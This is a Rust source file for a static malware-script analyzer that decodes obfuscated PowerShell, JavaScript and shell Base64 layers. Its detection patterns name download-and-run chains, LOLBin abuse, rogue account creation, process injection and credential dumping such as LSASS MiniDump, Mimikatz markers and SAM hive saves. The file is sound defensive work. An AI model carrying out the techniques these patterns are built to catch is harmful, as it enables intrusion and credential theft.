//! Static-only script analyzer and layered unmasker (never executes analyzed code).
//!
//! Unwraps PowerShell encoded commands (UTF-16LE Base64), JavaScript `atob`,
//! `String.fromCharCode`, literal string joins, and shell Base64 pipelines.
//! Every unwrapped layer is emitted as a child artifact and fed back through the engine.

use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD};
use regex::Regex;
use std::sync::LazyLock;
use viewpoint_core::{
    Analyzer, AnalyzerContext, AnalyzerOutput, Confidence, EvidenceStatus, ExtractedArtifact,
    FindingDraft, FormatCategory, Severity, TransformationStep, identify::is_mostly_printable_utf8,
};

const MAX_SCRIPT_INPUT_BYTES: usize = 512 * 1024;
const MAX_LAYER_OUTPUT_BYTES: usize = 256 * 1024;
const MAX_LAYERS_PER_ARTIFACT: usize = 16;
const MAX_FROMCHARCODE_ITEMS: usize = 16_384;
const MAX_JOINED_STR_LEN: usize = 64 * 1024;

static PS_ENC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(?:-(?:encodedcommand|encoded|enc|en|ec)\b|(?:\b(?:powershell|pwsh)(?:\.exe)?\b[^\r\n]{0,120}\s-e\b))\s+['"]?([A-Za-z0-9+/=]{16,})['"]?"#,
    )
    .expect("valid PS_ENC_RE")
});

static PS_FROMB64_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)FromBase64String\(\s*['"]([A-Za-z0-9+/=\s]{12,})['"]\s*\)"#)
        .expect("valid PS_FROMB64_RE")
});

static SHELL_B64_PIPE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(?:echo|printf)\s+(?:-[neE]+\s+)*['"]?([A-Za-z0-9+/=\s]{12,}?)['"]?\s*\|\s*(?:/(?:usr/)?bin/)?base64\s+(?:-d|-D|--decode)\b"#,
    )
    .expect("valid SHELL_B64_PIPE_RE")
});

static SHELL_B64_HERESTR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)base64\s+(?:-d|-D|--decode)\s*<<<\s*['"]?([A-Za-z0-9+/=]{12,})['"]?"#)
        .expect("valid SHELL_B64_HERESTR_RE")
});

static NET_USER_ADD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)\bnet(?:\.exe)?\s+user\s+("[^"]+"|[^\s/]+)(?:\s+("[^"]+"|[^\s/]+))?(?:[^\r\n]{0,160})?\s/add\b"#,
    )
    .expect("valid NET_USER_ADD_RE")
});

static NET_LOCALGROUP_ADD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)\bnet(?:\.exe)?\s+localgroup\s+("[^"]+"|[^\s/]+)\s+("[^"]+"|[^\s/]+)(?:[^\r\n]{0,120})?\s/add\b"#,
    )
    .expect("valid NET_LOCALGROUP_ADD_RE")
});

static USERADD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\b(?:useradd|adduser)\b[^\r\n|;&]{1,200}"#).expect("valid USERADD_RE")
});

static NEW_LOCALUSER_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\bNew-LocalUser\b[^\r\n|;]{1,240}"#).expect("valid NEW_LOCALUSER_RE")
});

static PS_NAME_ARG_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)-Name\s+("[^"]+"|'[^']+'|[^\s]+)"#).expect("valid PS_NAME_ARG_RE")
});

static PS_PASSWORD_ARG_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)-Password\s+(\([^)]+\)|"[^"]+"|'[^']+'|[^\s]+)"#)
        .expect("valid PS_PASSWORD_ARG_RE")
});

static USERADD_PASS_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)(?:-p|--password)\s+("[^"]+"|'[^']+'|[^\s]+)"#)
        .expect("valid USERADD_PASS_RE")
});

static LOLBIN_PATTERNS: LazyLock<Vec<(&'static str, Regex)>> = LazyLock::new(|| {
    let raw: &[(&str, &str)] = &[
        (
            "certutil urlcache/decode/encode abuse",
            r#"(?i)\bcertutil(?:\.exe)?\b[^\r\n]{0,180}(?:-urlcache\b|-decode\b|-encode\b)"#,
        ),
        (
            "bitsadmin transfer/job abuse",
            r#"(?i)\bbitsadmin(?:\.exe)?\b[^\r\n]{0,180}(?:/transfer\b|/create\b|/addfile\b)"#,
        ),
        (
            "mshta remote/script execution",
            r#"(?i)\bmshta(?:\.exe)?\b[^\r\n]{0,180}(?:https?://|vbscript:|javascript:)"#,
        ),
        (
            "regsvr32 scrobj/remote COM scriptlet",
            r#"(?i)\bregsvr32(?:\.exe)?\b[^\r\n]{0,180}(?:/i:https?://|\bscrobj\.dll\b|/s\s+/u\b)"#,
        ),
        (
            "rundll32 script/remote execution",
            r#"(?i)\brundll32(?:\.exe)?\b[^\r\n]{0,180}(?:javascript:|url\.dll,FileProtocolHandler|https?://|\\\\[^\s]+\\)"#,
        ),
        (
            "wmic remote/process execution",
            r#"(?i)\bwmic(?:\.exe)?\b[^\r\n]{0,180}(?:\bprocess\s+call\s+create\b|/node:)"#,
        ),
        (
            "msiexec remote package install",
            r#"(?i)\bmsiexec(?:\.exe)?\b[^\r\n]{0,180}/i\s+['"]?https?://"#,
        ),
        (
            "schtasks persistence task creation",
            r#"(?i)\bschtasks(?:\.exe)?\b[^\r\n]{0,180}/create\b[^\r\n]{0,180}/tr\b"#,
        ),
        (
            "sc service creation/reconfiguration",
            r#"(?i)\bsc(?:\.exe)?\s+(?:create|config)\b[^\r\n]{0,180}\bbinpath="#,
        ),
    ];
    raw.iter()
        .filter_map(|&(label, pat)| Regex::new(pat).ok().map(|re| (label, re)))
        .collect()
});

static DOWNLOAD_AND_RUN_PATTERNS: LazyLock<Vec<(&'static str, Regex)>> = LazyLock::new(|| {
    let raw: &[(&str, &str)] = &[
        (
            "curl piped to shell/interpreter",
            r#"(?i)\bcurl\b[^\r\n|;]{1,240}\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|dash|zsh|ash|ksh|python3?|perl|ruby)\b"#,
        ),
        (
            "wget piped to shell/interpreter",
            r#"(?i)\bwget\b[^\r\n|;]{1,240}\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|dash|zsh|ash|ksh|python3?|perl|ruby)\b"#,
        ),
        (
            "wget download-chmod-execute chain",
            r#"(?i)\bwget\b[^\r\n]{1,240}&&\s*chmod\s+\+x\b[^\r\n]{0,120}&&"#,
        ),
        (
            "curl download-chmod-execute chain",
            r#"(?i)\bcurl\b[^\r\n]{1,240}&&\s*chmod\s+\+x\b[^\r\n]{0,120}&&"#,
        ),
        (
            "PowerShell download and Invoke-Expression",
            r#"(?i)(?:\b(?:iex|Invoke-Expression)\b[^\r\n]{0,200}(?:DownloadString|DownloadFile|Invoke-WebRequest|\biwr\b|Net\.WebClient|\birm\b|Invoke-RestMethod)|(?:Invoke-WebRequest|\biwr\b|\birm\b|Invoke-RestMethod|DownloadString)[^\r\n]{0,200}\|\s*(?:iex|Invoke-Expression)\b)"#,
        ),
        (
            "PowerShell download and Start-Process",
            r#"(?i)(?:Invoke-WebRequest|\biwr\b|\birm\b|Invoke-RestMethod|DownloadFile|Net\.WebClient)[\s\S]{0,400}\bStart-Process\b"#,
        ),
        (
            "base64 decode piped to shell/interpreter",
            r#"(?i)\bbase64\s+(?:-d|-D|--decode)\b[^\r\n|;]{0,60}\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:sh|bash|dash|zsh|python3?|perl|ruby)\b"#,
        ),
        (
            "JavaScript fetch/XHR chained with eval",
            r#"(?i)\b(?:fetch|XMLHttpRequest)\b[\s\S]{0,180}\beval\s*\("#,
        ),
    ];
    raw.iter()
        .filter_map(|&(label, pat)| Regex::new(pat).ok().map(|re| (label, re)))
        .collect()
});

/// Static-only analyzer for scripts and source code (never executes analyzed code).
pub struct ScriptAnalyzer;

impl Analyzer for ScriptAnalyzer {
    fn name(&self) -> &'static str {
        "script"
    }

    fn applies_to(&self, ctx: &AnalyzerContext<'_>) -> bool {
        ctx.identification.primary.category == FormatCategory::Code
            || ctx.identification.primary.category == FormatCategory::Text
            || matches!(
                ctx.identification.primary.id.as_str(),
                "html" | "svg" | "xml"
            )
    }

    fn analyze(&self, ctx: &AnalyzerContext<'_>) -> AnalyzerOutput {
        let mut out = AnalyzerOutput::default();
        if ctx.data.is_empty() {
            return out;
        }
        let slice = &ctx.data[..ctx.data.len().min(MAX_SCRIPT_INPUT_BYTES)];
        let Ok(text) = std::str::from_utf8(slice) else {
            return out;
        };

        let is_code_like = ctx.identification.primary.category == FormatCategory::Code
            || matches!(ctx.identification.primary.id.as_str(), "html" | "svg");

        // 1. Static keyword observations (code/html/svg only to avoid noise in plain prose).
        if is_code_like {
            let rules: &[(&str, &str, Severity)] = &[
                ("eval(", "Dynamic code evaluation (eval)", Severity::Info),
                ("exec(", "Dynamic code execution (exec)", Severity::Info),
                ("subprocess.", "Subprocess execution API", Severity::Medium),
                (
                    "os.system",
                    "OS command execution (os.system)",
                    Severity::High,
                ),
                (
                    "child_process",
                    "Node.js child_process usage",
                    Severity::Medium,
                ),
                (
                    "Invoke-Expression",
                    "PowerShell Invoke-Expression",
                    Severity::High,
                ),
                (
                    "FromBase64String",
                    "Base64 decode routine",
                    Severity::Medium,
                ),
                ("curl ", "Shell curl invocation", Severity::Low),
                ("wget ", "Shell wget invocation", Severity::Low),
                ("/bin/sh", "Hardcoded /bin/sh reference", Severity::Low),
                ("<script", "Embedded HTML <script> tag", Severity::Low),
            ];

            for &(needle, title, sev) in rules {
                let search_text = if needle == "/bin/sh" && text.starts_with("#!") {
                    // Skip the shebang line so clean `#!/bin/sh` scripts don't trigger a LOW finding.
                    if let Some(nl) = text.find('\n') {
                        (&text[nl + 1..], nl + 1)
                    } else {
                        ("", 0)
                    }
                } else {
                    (text, 0)
                };
                if let Some(rel) = search_text.0.find(needle) {
                    let pos = search_text.1 + rel;
                    out.findings.push(FindingDraft {
                        title: title.to_string(),
                        category: "script_static".to_string(),
                        severity: sev,
                        confidence: Confidence::Confirmed,
                        status: EvidenceStatus::Heuristic,
                        description: format!("Static scan observed '{needle}' in text."),
                        evidence: needle.to_string(),
                        offset: Some(pos as u64),
                        extraction_hint: None,
                    });
                }
            }
        }

        // 2. Download-and-run behavior detection (exact evidence + offset).
        for (label, re) in DOWNLOAD_AND_RUN_PATTERNS.iter() {
            if let Some(m) = re.find(text) {
                let snippet = truncate_evidence(m.as_str(), 180);
                out.findings.push(FindingDraft {
                    title: format!("Download-and-run behavior ({label})"),
                    category: "script_security".to_string(),
                    severity: Severity::High,
                    confidence: Confidence::Confirmed,
                    status: EvidenceStatus::Confirmed,
                    description: format!(
                        "Static scan detected download-and-run pattern ({label}). Never executed."
                    ),
                    evidence: snippet,
                    offset: Some(m.start() as u64),
                    extraction_hint: None,
                });
            }
        }

        // 2b. Windows cmd.exe caret obfuscation and LOLBin dropper chains (static check only).
        detect_windows_lolbin_dropper(text, &mut out);

        // 2c. Account creation / persistence commands (exact username/password + offset).
        detect_account_creation(text, &mut out);

        // 2d. Extended LOLBin / living-off-the-land patterns.
        for (label, re) in LOLBIN_PATTERNS.iter() {
            if let Some(m) = re.find(text) {
                out.findings.push(FindingDraft {
                    title: format!("LOLBin abuse pattern ({label})"),
                    category: "script_security".to_string(),
                    severity: Severity::High,
                    confidence: Confidence::High,
                    status: EvidenceStatus::Confirmed,
                    description: format!(
                        "Static scan detected living-off-the-land pattern ({label}). Never executed."
                    ),
                    evidence: truncate_evidence(m.as_str(), 200),
                    offset: Some(m.start() as u64),
                    extraction_hint: None,
                });
            }
        }

        // 2e. Process-injection & credential-dumping indicator combinations (static presence only).
        detect_injection_and_cred_dump(text, &mut out);

        // 3. Layered static unmasking (only emit child artifacts if within decode depth).
        if ctx.decode_depth >= ctx.limits.max_decode_chain {
            return out;
        }

        let mut emitted = 0usize;
        let mut seen_payloads: Vec<Vec<u8>> = Vec::new();

        // 3a. PowerShell encoded commands (UTF-16LE Base64, fallback UTF-8 Base64).
        for cap in PS_ENC_RE.captures_iter(text) {
            if emitted >= MAX_LAYERS_PER_ARTIFACT {
                break;
            }
            let Some(m) = cap.get(1) else { continue };
            let Some(raw) = decode_base64_bounded(m.as_str()) else {
                continue;
            };
            let decoded = decode_utf16le_or_utf8(&raw);
            let Some(bytes) = decoded else { continue };
            if bytes.is_empty() || seen_payloads.contains(&bytes) {
                continue;
            }
            seen_payloads.push(bytes.clone());
            let name = format!("{}.ps_enc_{emitted}.txt", ctx.name);
            let start = cap.get(0).map_or(0, |x| x.start());
            out.findings.push(FindingDraft {
                title: "PowerShell encoded command unwrapped".to_string(),
                category: "script_unmask".to_string(),
                severity: Severity::Medium,
                confidence: Confidence::Confirmed,
                status: EvidenceStatus::Decoded,
                description: format!(
                    "Statically decoded PowerShell encoded command ({} bytes) for recursive analysis.",
                    bytes.len()
                ),
                evidence: truncate_evidence(&String::from_utf8_lossy(&bytes), 140),
                offset: Some(start as u64),
                extraction_hint: Some(name.clone()),
            });
            out.extracted.push(ExtractedArtifact {
                name,
                data: bytes,
                step: TransformationStep {
                    method: "powershell_encoded_command".to_string(),
                    detail: "PowerShell UTF-16LE Base64 command unwrap".to_string(),
                    offset: Some(start as u64),
                    length: cap.get(0).map(|x| x.len() as u64),
                },
                is_decode_step: true,
            });
            emitted += 1;
        }

        // 3b. PowerShell [Convert]::FromBase64String('...')
        for cap in PS_FROMB64_RE.captures_iter(text) {
            if emitted >= MAX_LAYERS_PER_ARTIFACT {
                break;
            }
            let Some(m) = cap.get(1) else { continue };
            let Some(raw) = decode_base64_bounded(m.as_str()) else {
                continue;
            };
            let Some(bytes) = decode_utf16le_or_utf8(&raw) else {
                continue;
            };
            if bytes.is_empty() || seen_payloads.contains(&bytes) {
                continue;
            }
            seen_payloads.push(bytes.clone());
            let name = format!("{}.ps_b64_{emitted}.txt", ctx.name);
            let start = cap.get(0).map_or(0, |x| x.start());
            out.findings.push(FindingDraft {
                title: "PowerShell FromBase64String payload unwrapped".to_string(),
                category: "script_unmask".to_string(),
                severity: Severity::Medium,
                confidence: Confidence::Confirmed,
                status: EvidenceStatus::Decoded,
                description: format!(
                    "Statically decoded FromBase64String payload ({} bytes).",
                    bytes.len()
                ),
                evidence: truncate_evidence(&String::from_utf8_lossy(&bytes), 140),
                offset: Some(start as u64),
                extraction_hint: Some(name.clone()),
            });
            out.extracted.push(ExtractedArtifact {
                name,
                data: bytes,
                step: TransformationStep {
                    method: "powershell_frombase64".to_string(),
                    detail: "PowerShell FromBase64String static decode".to_string(),
                    offset: Some(start as u64),
                    length: cap.get(0).map(|x| x.len() as u64),
                },
                is_decode_step: true,
            });
            emitted += 1;
        }

        // 3c. JavaScript atob(...) including literal string joins inside atob("a" + "b").
        for (start, end, joined) in extract_js_atob_calls(text) {
            if emitted >= MAX_LAYERS_PER_ARTIFACT {
                break;
            }
            let Some(raw) = decode_base64_bounded(&joined) else {
                continue;
            };
            if raw.is_empty() || !is_mostly_printable_utf8(&raw) || seen_payloads.contains(&raw) {
                continue;
            }
            seen_payloads.push(raw.clone());
            let name = format!("{}.js_atob_{emitted}.txt", ctx.name);
            out.findings.push(FindingDraft {
                title: "JavaScript atob() payload unwrapped".to_string(),
                category: "script_unmask".to_string(),
                severity: Severity::Medium,
                confidence: Confidence::Confirmed,
                status: EvidenceStatus::Decoded,
                description: format!(
                    "Statically decoded JavaScript atob() argument ({} bytes).",
                    raw.len()
                ),
                evidence: truncate_evidence(&String::from_utf8_lossy(&raw), 140),
                offset: Some(start as u64),
                extraction_hint: Some(name.clone()),
            });
            out.extracted.push(ExtractedArtifact {
                name,
                data: raw,
                step: TransformationStep {
                    method: "js_atob".to_string(),
                    detail: "JavaScript atob() static Base64 decode".to_string(),
                    offset: Some(start as u64),
                    length: Some((end - start) as u64),
                },
                is_decode_step: true,
            });
            emitted += 1;
        }

        // 3d. JavaScript String.fromCharCode(...)
        for (start, end, decoded) in extract_js_from_char_code(text) {
            if emitted >= MAX_LAYERS_PER_ARTIFACT {
                break;
            }
            let bytes = decoded.into_bytes();
            if bytes.len() < 4 || seen_payloads.contains(&bytes) {
                continue;
            }
            seen_payloads.push(bytes.clone());
            let name = format!("{}.js_charcode_{emitted}.txt", ctx.name);
            out.findings.push(FindingDraft {
                title: "JavaScript String.fromCharCode() unwrapped".to_string(),
                category: "script_unmask".to_string(),
                severity: Severity::Medium,
                confidence: Confidence::Confirmed,
                status: EvidenceStatus::Decoded,
                description: format!(
                    "Statically decoded String.fromCharCode() sequence ({} bytes).",
                    bytes.len()
                ),
                evidence: truncate_evidence(&String::from_utf8_lossy(&bytes), 140),
                offset: Some(start as u64),
                extraction_hint: Some(name.clone()),
            });
            out.extracted.push(ExtractedArtifact {
                name,
                data: bytes,
                step: TransformationStep {
                    method: "js_from_char_code".to_string(),
                    detail: "JavaScript String.fromCharCode() static decode".to_string(),
                    offset: Some(start as u64),
                    length: Some((end - start) as u64),
                },
                is_decode_step: true,
            });
            emitted += 1;
        }

        // 3e. JavaScript literal string joins (3+ adjacent quoted strings joined with +).
        for (start, end, joined) in extract_js_literal_joins(text) {
            if emitted >= MAX_LAYERS_PER_ARTIFACT {
                break;
            }
            if !is_interesting_joined_string(&joined) {
                continue;
            }
            let bytes = joined.into_bytes();
            if seen_payloads.contains(&bytes) {
                continue;
            }
            seen_payloads.push(bytes.clone());
            let name = format!("{}.js_join_{emitted}.txt", ctx.name);
            out.findings.push(FindingDraft {
                title: "JavaScript literal string join unwrapped".to_string(),
                category: "script_unmask".to_string(),
                severity: Severity::Info,
                confidence: Confidence::Confirmed,
                status: EvidenceStatus::Decoded,
                description: format!(
                    "Statically concatenated literal string fragments ({} bytes).",
                    bytes.len()
                ),
                evidence: truncate_evidence(&String::from_utf8_lossy(&bytes), 140),
                offset: Some(start as u64),
                extraction_hint: Some(name.clone()),
            });
            out.extracted.push(ExtractedArtifact {
                name,
                data: bytes,
                step: TransformationStep {
                    method: "js_literal_join".to_string(),
                    detail: "JavaScript literal string concatenation unwrap".to_string(),
                    offset: Some(start as u64),
                    length: Some((end - start) as u64),
                },
                is_decode_step: true,
            });
            emitted += 1;
        }

        // 3f. Shell Base64 pipelines (echo/printf ... | base64 -d, base64 -d <<< ...).
        for re in [&*SHELL_B64_PIPE_RE, &*SHELL_B64_HERESTR_RE] {
            for cap in re.captures_iter(text) {
                if emitted >= MAX_LAYERS_PER_ARTIFACT {
                    break;
                }
                let Some(m) = cap.get(1) else { continue };
                let Some(raw) = decode_base64_bounded(m.as_str()) else {
                    continue;
                };
                if raw.is_empty() || !is_mostly_printable_utf8(&raw) || seen_payloads.contains(&raw)
                {
                    continue;
                }
                seen_payloads.push(raw.clone());
                let name = format!("{}.sh_b64_{emitted}.txt", ctx.name);
                let start = cap.get(0).map_or(0, |x| x.start());
                out.findings.push(FindingDraft {
                    title: "Shell Base64 pipeline unwrapped".to_string(),
                    category: "script_unmask".to_string(),
                    severity: Severity::Medium,
                    confidence: Confidence::Confirmed,
                    status: EvidenceStatus::Decoded,
                    description: format!(
                        "Statically decoded shell Base64 pipeline ({} bytes) for recursive analysis.",
                        raw.len()
                    ),
                    evidence: truncate_evidence(&String::from_utf8_lossy(&raw), 140),
                    offset: Some(start as u64),
                    extraction_hint: Some(name.clone()),
                });
                out.extracted.push(ExtractedArtifact {
                    name,
                    data: raw,
                    step: TransformationStep {
                        method: "shell_base64_pipeline".to_string(),
                        detail: "Shell Base64 pipeline static decode".to_string(),
                        offset: Some(start as u64),
                        length: cap.get(0).map(|x| x.len() as u64),
                    },
                    is_decode_step: true,
                });
                emitted += 1;
            }
        }

        out
    }
}

fn detect_injection_and_cred_dump(text: &str, out: &mut AnalyzerOutput) {
    let lower = text.to_ascii_lowercase();

    // Classic remote-thread process injection API triad.
    if let (Some(p1), Some(_), Some(_)) = (
        lower.find("virtualallocex"),
        lower.find("writeprocessmemory"),
        lower.find("createremotethread"),
    ) {
        out.findings.push(FindingDraft {
            title: "Process injection API triad present".to_string(),
            category: "binary_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::High,
            status: EvidenceStatus::Confirmed,
            description: "Static text contains VirtualAllocEx + WriteProcessMemory + CreateRemoteThread together (static presence only).".to_string(),
            evidence: "VirtualAllocEx, WriteProcessMemory, CreateRemoteThread".to_string(),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }

    // Process hollowing API combination.
    if let (Some(p1), Some(_)) = (
        lower.find("ntunmapviewofsection"),
        lower.find("setthreadcontext"),
    ) {
        out.findings.push(FindingDraft {
            title: "Process hollowing API combination present".to_string(),
            category: "binary_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::High,
            status: EvidenceStatus::Confirmed,
            description: "Static text contains NtUnmapViewOfSection + SetThreadContext together (static presence only).".to_string(),
            evidence: "NtUnmapViewOfSection, SetThreadContext".to_string(),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }

    // LSASS credential dumping patterns.
    if let (Some(p1), Some(_)) = (lower.find("comsvcs.dll"), lower.find("minidump")) {
        out.findings.push(FindingDraft {
            title: "LSASS dump pattern (comsvcs.dll MiniDump)".to_string(),
            category: "credential_access".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: "Static text references comsvcs.dll MiniDump (common LSASS memory dumping technique).".to_string(),
            evidence: "comsvcs.dll MiniDump".to_string(),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    } else if let (Some(p1), Some(_)) = (lower.find("minidumpwritedump"), lower.find("lsass")) {
        out.findings.push(FindingDraft {
            title: "LSASS dump pattern (MiniDumpWriteDump + lsass)".to_string(),
            category: "credential_access".to_string(),
            severity: Severity::High,
            confidence: Confidence::High,
            status: EvidenceStatus::Confirmed,
            description: "Static text combines MiniDumpWriteDump with lsass reference.".to_string(),
            evidence: "MiniDumpWriteDump, lsass".to_string(),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }
    if let Some(p1) = lower.find("sekurlsa::logonpasswords") {
        out.findings.push(FindingDraft {
            title: "Credential dumping tool marker (sekurlsa::logonpasswords)".to_string(),
            category: "credential_access".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: "Static text contains Mimikatz command marker 'sekurlsa::logonpasswords'."
                .to_string(),
            evidence: "sekurlsa::logonpasswords".to_string(),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }

    // SAM / SYSTEM / NTDS hive extraction.
    if let Some(p1) = lower.find("reg save")
        && (lower.contains("hklm\\sam")
            || lower.contains("hklm\\system")
            || lower.contains("hklm\\security"))
    {
        out.findings.push(FindingDraft {
            title: "Registry credential hive dump command (reg save HKLM\\SAM/SYSTEM)".to_string(),
            category: "credential_access".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description:
                "Static text contains reg save targeting Windows credential registry hives."
                    .to_string(),
            evidence: truncate_evidence(&text[p1..text.len().min(p1 + 120)], 120),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }
    if let Some(p1) = lower.find("ntdsutil")
        && lower.contains("create full")
    {
        out.findings.push(FindingDraft {
            title: "Active Directory NTDS dump pattern (ntdsutil create full)".to_string(),
            category: "credential_access".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: "Static text contains ntdsutil IFM database dump command.".to_string(),
            evidence: truncate_evidence(&text[p1..text.len().min(p1 + 120)], 120),
            offset: Some(p1 as u64),
            extraction_hint: None,
        });
    }
}

fn detect_account_creation(text: &str, out: &mut AnalyzerOutput) {
    for cap in NET_USER_ADD_RE.captures_iter(text) {
        let Some(full) = cap.get(0) else {
            continue;
        };
        let user = cap.get(1).map_or("", |m| m.as_str()).trim();
        let pass = cap
            .get(2)
            .map(|m| m.as_str().trim())
            .filter(|p| !p.starts_with('/'));
        let detail = match pass {
            Some(p) => format!(
                "Account creation command detected (username={user}, password={p}). Never executed."
            ),
            None => format!("Account creation command detected (username={user}). Never executed."),
        };
        out.findings.push(FindingDraft {
            title: "Account creation command (net user /add)".to_string(),
            category: "script_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: detail,
            evidence: truncate_evidence(full.as_str(), 220),
            offset: Some(full.start() as u64),
            extraction_hint: None,
        });
    }

    for cap in NET_LOCALGROUP_ADD_RE.captures_iter(text) {
        let Some(full) = cap.get(0) else {
            continue;
        };
        let group = cap.get(1).map_or("", |m| m.as_str()).trim();
        let member = cap.get(2).map_or("", |m| m.as_str()).trim();
        out.findings.push(FindingDraft {
            title: "Local group membership modification (net localgroup /add)".to_string(),
            category: "script_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: format!(
                "Account persistence command detected (group={group}, member={member}). Never executed."
            ),
            evidence: truncate_evidence(full.as_str(), 220),
            offset: Some(full.start() as u64),
            extraction_hint: None,
        });
    }

    for m in USERADD_RE.find_iter(text) {
        let cmd = m.as_str();
        let pass = USERADD_PASS_RE
            .captures(cmd)
            .and_then(|c| c.get(1))
            .map(|x| x.as_str().trim());
        let user = cmd.split_whitespace().last().unwrap_or("");
        let detail = match pass {
            Some(p) => format!(
                "Unix account creation command detected (username={user}, password={p}). Never executed."
            ),
            None => {
                format!("Unix account creation command detected (username={user}). Never executed.")
            }
        };
        out.findings.push(FindingDraft {
            title: "Account creation command (useradd/adduser)".to_string(),
            category: "script_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: detail,
            evidence: truncate_evidence(cmd, 220),
            offset: Some(m.start() as u64),
            extraction_hint: None,
        });
    }

    for m in NEW_LOCALUSER_RE.find_iter(text) {
        let cmd = m.as_str();
        let user = PS_NAME_ARG_RE
            .captures(cmd)
            .and_then(|c| c.get(1))
            .map(|x| x.as_str().trim());
        let pass = PS_PASSWORD_ARG_RE
            .captures(cmd)
            .and_then(|c| c.get(1))
            .map(|x| x.as_str().trim());
        let mut meta_parts = Vec::new();
        if let Some(u) = user {
            meta_parts.push(format!("username={u}"));
        }
        if let Some(p) = pass {
            meta_parts.push(format!("password={p}"));
        }
        let detail = if meta_parts.is_empty() {
            "PowerShell local account creation command detected. Never executed.".to_string()
        } else {
            format!(
                "PowerShell local account creation command detected ({}). Never executed.",
                meta_parts.join(", ")
            )
        };
        out.findings.push(FindingDraft {
            title: "Account creation command (New-LocalUser)".to_string(),
            category: "script_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::Confirmed,
            status: EvidenceStatus::Confirmed,
            description: detail,
            evidence: truncate_evidence(cmd, 220),
            offset: Some(m.start() as u64),
            extraction_hint: None,
        });
    }
}

fn detect_windows_lolbin_dropper(text: &str, out: &mut AnalyzerOutput) {
    let lower = text.to_ascii_lowercase();
    let has_cmd_exec = (lower.contains("cmd.exe") && lower.contains("/c"))
        || lower.contains("cmd /c")
        || lower.starts_with("/c ");
    let deobf_lc = if lower.contains('^') {
        lower.replace('^', "")
    } else {
        lower.clone()
    };
    let caret_obf_cmds = [
        "start",
        "cmd.exe",
        "powershell",
        "forfiles",
        "rundll32",
        "mshta",
        "wscript",
        "cscript",
        "certutil",
    ];
    let has_caret_obf = lower.contains('^')
        && lower
            .split(|c: char| c.is_whitespace() || matches!(c, '(' | ')' | '"' | '\'' | '&' | '|'))
            .any(|tok| {
                if !tok.contains('^') {
                    return false;
                }
                let stripped = tok.replace('^', "");
                caret_obf_cmds.contains(&stripped.as_str())
            });

    let mut hits: Vec<&'static str> = Vec::new();
    if deobf_lc.contains("jsc.exe") {
        hits.push("jsc.exe");
    }
    if deobf_lc.contains("forfiles") && deobf_lc.contains("/c ") {
        hits.push("forfiles /C");
    }
    if deobf_lc.contains("process.start") {
        hits.push("Process.Start");
    }
    if has_caret_obf {
        hits.push("caret-obfuscated command");
    }
    if !hits.is_empty() && (has_cmd_exec || has_caret_obf || hits.len() >= 2) {
        out.findings.push(FindingDraft {
            title: "Obfuscated Windows LOLBin dropper pattern".to_string(),
            category: "script_security".to_string(),
            severity: Severity::High,
            confidence: Confidence::High,
            status: EvidenceStatus::Heuristic,
            description: format!(
                "Static scan detected Windows dropper/LOLBin indicators: {}. Never executed.",
                hits.join(", ")
            ),
            evidence: hits.join(", "),
            offset: Some(0),
            extraction_hint: None,
        });
    }
}

fn truncate_evidence(s: &str, max_chars: usize) -> String {
    let cleaned: String = s
        .chars()
        .map(|c| {
            if c == '\r' || c == '\n' || c == '\t' {
                ' '
            } else {
                c
            }
        })
        .collect();
    let trimmed = cleaned.trim();
    if trimmed.chars().count() <= max_chars {
        trimmed.to_string()
    } else {
        let prefix: String = trimmed.chars().take(max_chars).collect();
        format!("{prefix}...")
    }
}

fn decode_base64_bounded(input: &str) -> Option<Vec<u8>> {
    let cleaned: String = input
        .chars()
        .filter(|c| !c.is_ascii_whitespace())
        .take(MAX_LAYER_OUTPUT_BYTES.saturating_mul(2))
        .collect();
    if cleaned.len() < 8 {
        return None;
    }
    let decoded = STANDARD
        .decode(cleaned.as_bytes())
        .or_else(|_| STANDARD_NO_PAD.decode(cleaned.trim_end_matches('=').as_bytes()))
        .ok()?;
    if decoded.is_empty() || decoded.len() > MAX_LAYER_OUTPUT_BYTES {
        return None;
    }
    Some(decoded)
}

/// Decode UTF-16LE bytes (common in PowerShell `-EncodedCommand`) when they clearly represent
/// UTF-16LE text; otherwise accept mostly-printable UTF-8 bytes directly.
